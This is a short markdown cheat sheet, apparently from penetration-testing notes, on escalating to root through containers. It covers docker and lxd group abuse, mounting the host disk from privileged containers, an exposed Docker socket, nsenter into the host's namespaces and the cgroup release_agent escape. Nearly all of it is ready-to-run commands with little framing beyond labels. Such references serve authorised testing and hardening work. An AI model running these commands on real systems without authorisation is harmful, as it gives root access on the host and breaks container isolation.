---
title: Containers, Docker and LXD
description: docker and lxd group membership, container breakout checks, privileged containers, exposed Docker sockets, and namespace escapes.
status: unverified
origin: privilege-escalation/linux-privesc.md §11, §14
related:
  - linux-privilege-escalation/suid-and-capabilities
---

```bash
id | grep -E "docker|lxd"
# docker group = root:
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# lxd/lxc group:
lxc init alpine privesc -c security.privileged=true
lxc config device add privesc host disk source=/ path=/mnt/root recursive=true
lxc start privesc; lxc exec privesc /bin/sh   # /mnt/root = host /
# Container breakout checks
cat /proc/1/cgroup; ls -la /.dockerenv
capsh --print                                  # look for dangerous caps
mount | grep -i docker
```

## Container escapes

```bash
# Privileged container: mount the host disk
fdisk -l ; mount /dev/sda1 /mnt ; chroot /mnt
# cgroup release_agent escape (privileged / cap_sys_admin)
# write a release_agent that runs a payload on the host; see release_agent PoCs
# Exposed docker socket
ls -la /var/run/docker.sock && docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh
# /proc of host mounted, or host PID namespace (nsenter)
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```
